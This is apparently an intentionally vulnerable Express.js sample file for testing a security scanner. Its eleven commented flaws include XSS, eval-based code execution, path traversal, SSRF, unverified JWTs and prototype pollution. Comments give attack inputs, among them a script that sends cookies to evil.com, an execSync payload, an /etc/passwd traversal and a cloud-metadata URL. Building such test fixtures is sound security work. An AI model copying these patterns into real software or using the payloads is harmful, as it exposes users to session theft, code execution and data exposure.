// ============================================================
// WARNING: This file is INTENTIONALLY VULNERABLE.
// Part of the local-ai-security-scanner sample repo.
// DO NOT use any of this code in production.
// ============================================================

const express = require('express');
const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// VULNERABILITY 1: Hardcoded API key and JWT secret committed to source control.
// Anyone with repo access (or access to the compiled bundle) can impersonate
// the service or forge tokens.
const STRIPE_SECRET_KEY    = "DEMO_STRIPE_KEY_PLACEHOLDER";
const JWT_SECRET           = "DEMO_JWT_SECRET_PLACEHOLDER";
const INTERNAL_API_KEY     = "DEMO_INTERNAL_API_KEY_PLACEHOLDER";


// ── Insecure HTML rendering ────────────────────────────────────────────────────

// VULNERABILITY 2: Reflected XSS — user-supplied `name` is embedded directly
// into the HTML response without encoding. An attacker can craft:
//   GET /hello?name=<script>document.location='https://evil.com?c='+document.cookie</script>
app.get('/hello', (req, res) => {
    const name = req.query.name || 'World';
    // BAD — never interpolate user input into raw HTML
    res.send(`<h1>Hello, ${name}!</h1>`);
});


// VULNERABILITY 3: Stored XSS via innerHTML — if `comment` comes from a
// database where it was stored without sanitisation, any stored script tag
// will execute in every visitor's browser.
app.get('/comment', (req, res) => {
    const comment = req.query.comment || '';
    // Imagine this string is fetched from the DB, then injected with innerHTML
    res.send(`
        <html>
          <body>
            <div id="comment"></div>
            <script>
              // BAD — setting innerHTML with untrusted content enables stored XSS
              document.getElementById('comment').innerHTML = "${comment}";
            </script>
          </body>
        </html>
    `);
});


// ── Unsafe eval / code execution ──────────────────────────────────────────────

// VULNERABILITY 4: eval() on user-supplied input — an attacker can inject
// arbitrary JavaScript that runs with the privileges of the Node.js process,
// leading to Remote Code Execution (RCE):
//   POST /calculate  body: { "expr": "require('child_process').execSync('id')" }
app.post('/calculate', (req, res) => {
    const expr = req.body.expr;
    try {
        // BAD — eval() with user input is effectively an RCE backdoor
        const result = eval(expr);
        res.json({ result });
    } catch (e) {
        res.status(400).json({ error: e.message });
    }
});


// ── Path traversal ─────────────────────────────────────────────────────────────

// VULNERABILITY 5: Path traversal — the `file` parameter is not sanitised.
// An attacker can read arbitrary files on the server:
//   GET /file?name=../../etc/passwd
const fs = require('fs');
const path = require('path');

app.get('/file', (req, res) => {
    const filename = req.query.name;
    // BAD — path.join alone does NOT prevent traversal; no realpath check
    const filePath = path.join(__dirname, 'uploads', filename);
    fs.readFile(filePath, 'utf8', (err, data) => {
        if (err) return res.status(404).send('Not found');
        res.send(data);
    });
});


// ── Missing CSRF protection ────────────────────────────────────────────────────

// VULNERABILITY 6: No CSRF token on state-changing POST endpoint. An attacker
// can host a hidden form on their site that silently submits to this endpoint
// using the victim's session cookie.
app.post('/transfer', (req, res) => {
    const { to_account, amount } = req.body;
    // No CSRF token check, no origin validation
    // BAD — performs fund transfer without verifying request origin
    console.log(`Transferring $${amount} to ${to_account}`);
    res.json({ status: 'transferred', amount, to_account });
});


// ── Insecure JWT verification ──────────────────────────────────────────────────

// VULNERABILITY 7: Manual, flawed JWT verification — decoding without signature
// validation, plus using a hardcoded secret (defined above). An attacker who
// knows or guesses the secret can forge admin tokens.
const Buffer = require('buffer').Buffer;

function decodeJwt(token) {
    // BAD — only base64-decodes the payload; does NOT verify the signature
    const parts = token.split('.');
    if (parts.length !== 3) return null;
    const payload = Buffer.from(parts[1], 'base64').toString('utf8');
    return JSON.parse(payload);
}

app.get('/profile', (req, res) => {
    const token = req.headers['authorization']?.replace('Bearer ', '');
    if (!token) return res.status(401).json({ error: 'No token' });

    const user = decodeJwt(token);   // signature never checked!
    if (!user) return res.status(401).json({ error: 'Invalid token' });

    res.json({ user });
});


// ── Server-Side Request Forgery (SSRF) ────────────────────────────────────────

// VULNERABILITY 8: SSRF — the user controls the URL that the server fetches.
// An attacker can use this to probe internal services:
//   POST /fetch  body: { "url": "http://169.254.169.254/latest/meta-data/" }
const http  = require('http');
const https = require('https');

app.post('/fetch', (req, res) => {
    const { url } = req.body;
    // BAD — no URL allow-list, no block of private/link-local ranges
    const client = url.startsWith('https') ? https : http;
    client.get(url, (response) => {
        let data = '';
        response.on('data', chunk => data += chunk);
        response.on('end', () => res.send(data));
    }).on('error', err => res.status(500).send(err.message));
});


// ── Prototype pollution ────────────────────────────────────────────────────────

// VULNERABILITY 9: Prototype pollution via recursive merge — an attacker can
// send { "__proto__": { "isAdmin": true } } and pollute Object.prototype for
// the entire process.
function merge(target, source) {
    for (const key of Object.keys(source)) {
        // BAD — no check for __proto__, constructor, or prototype keys
        if (typeof source[key] === 'object' && source[key] !== null) {
            if (!target[key]) target[key] = {};
            merge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
    return target;
}

app.post('/settings', (req, res) => {
    const userSettings = {};
    merge(userSettings, req.body);   // attacker-controlled deep merge
    res.json({ settings: userSettings });
});


// ── Weak random token generation ──────────────────────────────────────────────

// VULNERABILITY 10: Math.random() is NOT cryptographically secure. Tokens
// generated this way are predictable and can be guessed by an attacker.
app.get('/reset-token', (req, res) => {
    // BAD — use crypto.randomBytes() instead
    const token = Math.random().toString(36).substring(2);
    res.json({ reset_token: token });
});


app.listen(3000, () => {
    console.log('Server running on port 3000');
    // VULNERABILITY 11: Printing secrets to stdout / logs at startup
    console.log('Stripe key:', STRIPE_SECRET_KEY);
    console.log('JWT secret:', JWT_SECRET);
});
